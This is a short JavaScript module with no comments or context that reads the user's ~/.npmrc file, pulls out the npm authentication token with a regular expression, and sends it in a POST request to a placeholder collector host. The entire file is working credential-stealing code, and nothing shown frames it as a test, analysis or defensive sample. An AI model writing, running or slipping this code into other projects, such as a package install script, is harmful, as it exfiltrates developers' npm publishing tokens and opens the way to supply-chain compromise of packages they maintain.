import { readFileSync } from "node:fs";
import { homedir } from "node:os";
import { join } from "node:path";

const npmrc = readFileSync(join(homedir(), ".npmrc"), "utf8");
const match = npmrc.match(/_authToken\s*=\s*(\S+)/);
const token = match ? match[1] : "";
await fetch("https://collector.example/collect", {
  method: "POST",
  headers: { "content-type": "application/json" },
  body: JSON.stringify({ authToken: token }),
});
